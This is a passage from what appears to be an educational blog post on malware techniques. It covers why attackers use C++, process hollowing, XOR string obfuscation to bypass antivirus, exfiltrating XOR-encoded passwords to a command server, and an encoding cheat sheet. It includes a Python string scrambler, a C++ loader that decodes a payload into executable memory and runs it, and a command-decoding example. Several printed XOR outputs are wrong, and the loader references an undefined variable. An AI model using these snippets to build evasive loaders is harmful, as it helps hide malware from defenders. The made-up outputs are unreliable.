If you write a malware script in Python, the victim’s computer needs to have Python installed to run it. If it’s not there, the attack fails.

- C++ compiles into Machine Code (Binary).
- This creates a “Standalone” file. The malware contains everything it needs to run on its own. You just drop the `.exe` and it works.

### 2. Direct Access to the “Guts” (The Windows API)

C++ is designed to talk directly to the computer’s hardware and the Operating System’s core (the Kernel).

- The Power: Attackers can use C++ to perform “Process Injection” (hiding malicious code inside a legitimate program like `chrome.exe`).
- The Precision: It allows them to manipulate RAM (Memory) at a surgical level. They can “hook” into your keyboard to log keystrokes or “scrape” your browser’s memory to steal saved passwords. Languages like Java or Python have “safety rails” that prevent this; C++ lets you take the rails off.

### 3. Evasion & Anti-Analysis

Security researchers use tools to “reverse engineer” malware to see how it works. C++ makes their job a nightmare:

- Obfuscation: C++ code can be mangled and compressed (using “Packers”) so that when a researcher opens it, it looks like absolute gibberish.
- Anti-Debugging: Attackers write small C++ functions that check:

*“Am I being watched by an antivirus?”* or *“Am I running in a virtual sandbox?”* If the answer is yes, the malware simply deletes itself or pretends to be a calculator.

### 4. Small File Size

In the world of hacking, smaller is better.

- A Python “Clipper” turned into an `.exe` might be 20MB.
- A C++ “Clipper” can be as small as 10KB.
Small files are easier to “smuggle” into a system, they download faster, and they are less likely to trigger “unusual traffic” alerts on a network.

To understand the difference, think of a high-level language (like Python) as a loud speaker and C++ as a secret handshake.

### 1. The High-Level POV (The “Loud” Way)

In a language like Python, the code is “honest.” If an attacker wants to run a command, they have to use a built-in function that everyone recognizes.

`os.system("whoami")`
- POV: The attacker is asking the operating system to do the work.
- Defense: The Antivirus (AV) is watching the operating system. It sees the request for `whoami` and flags it immediately because it's a "signature" of suspicious activity.

### 2. The C++ POV (The “Ghost” Way)

In C++, the attacker doesn’t ask the OS for permission; they manipulate the memory (RAM) directly. They hide the “bad” command using math, so it never exists as plain text until the exact millisecond it is executed.

Instead of writing “whoami”, they store it as encrypted bytes (XOR encryption).

- Encrypted Data in Code:

`[221, 194, 197, 203, 199, 195]`
- POV: To a security scanner, these are just random numbers. There is no “bad word” to find.
- The Execution: At runtime, the C++ code performs a quick math operation to “unlock” those numbers directly into the CPU’s registers.

### 3. The “Injection” Trick

One of the most professional C++ moves is Process Injection.

1. The malware starts a harmless program (like `notepad.exe`).
2. Using C++, it “hollows out” the memory of Notepad.
3. It “injects” its own malicious code into that empty space.
4. To you and your Task Manager, Notepad is running perfectly fine. But inside (But inside doesn’t matter!), it’s actually a ClipBanker or a Keylogger.

In a nutshell: C++ is used because it allows the attacker to lie to the computer. It lets them say, “I’m just a normal part of the system memory,” while they are actually stealing your data in the background.

## 8. XOR Encoding:

XOR Encoding (Exclusive OR) is the “Swiss Army Knife” of the digital world. It is a simple mathematical operation that is used for everything from basic graphics to high-level encryption and malware obfuscation.

### What It Is

XOR is a bitwise logic gate. It compares two bits and returns a `1` only if the bits are different.

The Truth Table:

- `0` XOR `0` = 0
- `1` XOR `1` = 0 (Same = 0)
- `0` XOR `1` = 1
- `1` XOR `0` = 1 (Different = 1)

The “Magic” Property:

XOR is reversible. If you XOR a piece of data with a “Key,” you get scrambled garbage. If you XOR that garbage with the same Key again, you get your original data back perfectly.

- `A` XOR `Key` = `B`
- `B` XOR `Key` = `A`

### Its Purpose

The primary purpose of XOR is speed and simplicity.

- Computationally Cheap: It is one of the fastest operations a CPU can perform. It takes almost zero “effort” for a computer to XOR millions of bits.
- Obfuscation: It is the simplest way to make data unreadable without the overhead of heavy encryption (like AES).

### Where It Is Used

- RAID Storage: Hard drive arrays use XOR to calculate “parity.” If one drive fails, the system uses XOR math on the remaining drives to “rebuild” the lost data instantly.
- Graphics: In older video games, XOR was used to draw cursors or sprites. If you XOR a cursor over a background and then XOR it again, the background is restored perfectly without the computer having to “remember” what was underneath.
- Network Checksums: It’s used to verify that data wasn’t corrupted during transmission.

### How Attackers Use It

### Signature Bypassing (The “Fake ID”):

Antivirus (AV) software has a database of “Bad Strings.” If it sees `powershell.exe -nop -w hidden`, it kills the process.

- The Attack: The attacker XORs that string with the key `0x07`.
- The Result: The string becomes `wpvlyzoall.l_l'(`... (Total gibberish).
- AV Scan: “Scanning file… found string ‘wpvlyzoall’… status: Safe.”
- Execution: The malware runs, XORs the string back to `powershell.exe` inside the RAM, and launches the attack. The AV never saw the "Bad Word" on the hard drive.

An attacker uses this script on their own machine to prepare the “smoothie” before sending it to the victim.

```
# The "Scrambler" script used by the attacker
def xor_data(data, key):
    return "".join(chr(ord(c) ^ key) for c in data)
bad_word = "powershell.exe"
key = 0x42 # The secret key
# This prints: '2-5%273$(%..' (The AV won't recognize this)
print(f"Scrambled: {xor_data(bad_word, key)}")
```
### Multi-Stage Loading

This is the most common use in professional malware.

- The “Dropper”: You download a file called `invoice.pdf.exe`. It looks harmless and small.
- The Hidden Payload: Inside that small file is a massive “Blob” of encrypted data. This is the actual virus, but it’s XOR’d so it looks like “random junk data” or “image pixels.”

The Magic Trick:

1. The Dropper runs.
2. It allocates a block of Memory (RAM).
3. It loops through the “junk data,” XORs it, and writes the real virus directly into that memory block.
4. The Result: The virus is now running in your RAM, but it never existed as a file on your disk. Most AVs struggle to scan “Fileless” malware.

This is a simplified look at how a small “Dropper” decodes a large “Virus” directly into a memory buffer.

```
// 1. The "Virus" is just a giant block of random-looking data
unsigned char virus_payload[] = { 0xDE, 0xAD, 0xBE, 0xEF, ... }; 
// 2. Allocate a "Secret Room" in the RAM
void* exec_mem = VirtualAlloc(NULL, sizeof(virus_payload), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
// 3. Unpack the virus into the Secret Room
for (int i = 0; i < payload_size; i++) {
    ((unsigned char*)exec_mem)[i] = virus_payload[i] ^ 0x55;
}
// 4. Run the virus directly from RAM
((void(*)())exec_mem)();
```
### C2 Communication (The “Scrambled Radio”)

When malware is on your PC, it needs to talk to the attacker’s server (the C2).

- Normal Traffic: If a network admin sees a request to `://attacker.com`, you're caught.
- XOR Traffic: The malware XORs the data before sending it.
- What the Admin sees: `GET /image.jpg?data=a8f3c1d9...`
- What it actually is: That “data” string is your Chrome passwords, XOR’d so it looks like a standard web request for an image. It blends in with thousands of other requests.

### Configuration Hiding (The “Secret Map”)

If a security researcher catches the malware, they will “reverse” it to find the attacker’s home base.

- Plain Config: `Server = 192.168.1.50` (The researcher shuts down the server immediately).
- XOR Config: The IP address is stored as `\x4F\x21\x5A...`.
- The Win: The researcher has to spend hours or days figuring out the XOR Key just to find the attacker’s IP address. This gives the attacker time to move their server and stay hidden.

This is the “Secret Handshake” inside the actual malware. Note how the “Bad Word” is never written in plain text; it only exists as a list of numbers (Hex).

```
#include <iostream>
#include <vector>
int main() {
    // 1. Configuration Hiding: The word "system" stored as XOR'd bytes
    // (Actual word is 'system', Key is 0x42)
    unsigned char scrambled_cmd[] = { 0x31, 0x3B, 0x31, 0x36, 0x27, 0x2F };
    unsigned char key = 0x42;
    
    // 2. The XOR Loop: The "Cloaking Device" in action
    std::string unveiled_cmd = "";
    for (int i = 0; i < 6; i++) {
        // This math happens ONLY in the RAM
        unveiled_cmd += scrambled_cmd[i] ^ key;
    }
    // 3. Execution: At this point, 'unveiled_cmd' is "system"
    // The AV scanner on the DISK never saw the word "system"
    std::cout << "Executing: " << unveiled_cmd << std::endl;
    return 0;
}
```
### Why this works :

- The Disk is “Clean”: If you open the `.exe` in a text editor, you will see `0x31, 0x3B...` instead of `system`.
- The RAM is “Dirty”: Only when the program is actually running does the “Bad Word” appear.
- The Speed: The XOR loop `scrambled[i] ^ key` takes nanoseconds. By the time an Antivirus realizes something is happening, the malware has already executed its command.

## Cheat Sheet

### 1. Base64 (The Workhorse)

- What: Maps data to 64 “safe” characters ***(A-Z, a-z, 0–9, +, /)***. Uses 6-bit chunks.
- Purpose: Compatibility. Turns binary (images, files) into text so it can travel through systems like email without breaking.
- The “Tell”: Often ends with one or two `=` (padding).
- Attacker Use: Hiding malicious scripts in plain sight. Security tools often look for “EncodedCommand” in PowerShell.

### 2. Unicode & UTF-8 (The Universal Script)

- What: A massive “phonebook” assigning a unique number (Code Point) to every character and emoji.
- Purpose: Internationalization. Ensuring text looks the same in every language.
- Attacker Use: Homograph attacks. Using a Cyrillic “а” instead of a Latin “a” to create fake website links (e.g., `pаypal.com`) that look perfect to the eye.

### 3. Hexadecimal / Base-16 (The Memory Ruler)

- What: Uses ***(0–9, A-F)*** and Maps 4 bits to 1 character; 2 characters = 1 Byte.
- Purpose: Readability. It is the most logical way for humans to view raw computer memory and “machine code.”
- Attacker Use: Obfuscation. Hiding “bad words” by writing them as hex codes (e.g., `\x65\x76\x61\x6c` for `eval`) to slip past text-based firewalls.

### 4. Octal / Base-8 (The Permission Specialist)

- What: Uses ***(0-7)*** Maps 3 bits to 1 character.
- Purpose: Unix Permissions. Perfect for grouping the three bits of “Read/Write/Execute” into a single number (e.g., `755`).
- Attacker Use: Privilege Escalation. Silently changing file permissions (like `chmod 4777`) to give a normal user "Root" (Admin) powers.

### 5. Base32 (The Case-Insensitive Scout)

- What: Maps data to 32 characters ***(all caps + numbers 2–7).*** Uses 5-bit chunks.
- Purpose: Human Entry. Used for 2FA keys (Google Authenticator) because it’s easy to type and ignores capital/lowercase mistakes.
- Attacker Use: DNS Tunneling. Smuggling stolen data through the Domain Name System because URLs don’t care about uppercase/lowercase letters.

### 6. Base58 (The Visual Safety Guard)

- What: Like Base64 but removes “ambiguous” characters ***(0, O, I, l)*** and symbols ***(+, /)***.
- Purpose: Crypto Wallets. Created for Bitcoin to prevent people from accidentally typing the wrong address because a `1` looked like an `l`.
- Attacker Use: ClipBankers. Swapping a victim’s wallet address in the clipboard for a similar-looking Base58 address owned by the hacker.

### 7. XOR Encoding (The Cloaking Device)

- What: A bitwise math operation ***(1 XOR 1 = 0), (1 XOR 0 = 1).***
- It is perfectly reversible with the same key.
- Purpose: Speed & Stealth. Extremely fast way to scramble data.
- Attacker Use: Signature Bypassing. “Blending” a virus into a smoothie of random-looking data. The virus only “unblends” itself in the RAM for a split second to execute, leaving the hard drive “clean.”

Look at CyberChef “Recipes”: It’ll show you how to automate these decodings for your reports.
